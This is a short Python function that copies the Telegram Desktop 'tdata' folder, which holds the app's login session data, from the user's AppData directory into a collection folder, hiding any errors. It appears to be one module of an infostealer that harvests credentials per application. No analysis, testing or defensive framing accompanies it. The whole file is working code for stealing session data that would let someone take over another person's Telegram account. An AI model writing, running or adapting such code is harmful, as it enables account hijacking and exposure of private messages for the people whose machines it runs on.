import os, shutil

def collect(out_dir: str):
    tdir = os.path.join(out_dir, "telegram")
    os.makedirs(tdir, exist_ok=True)
    root = os.path.expandvars(r"%APPDATA%\Telegram Desktop\tdata")
    if os.path.isdir(root):
        try:
            shutil.copytree(root, os.path.join(tdir, "tdata"), dirs_exist_ok=True)
        except Exception:
            pass
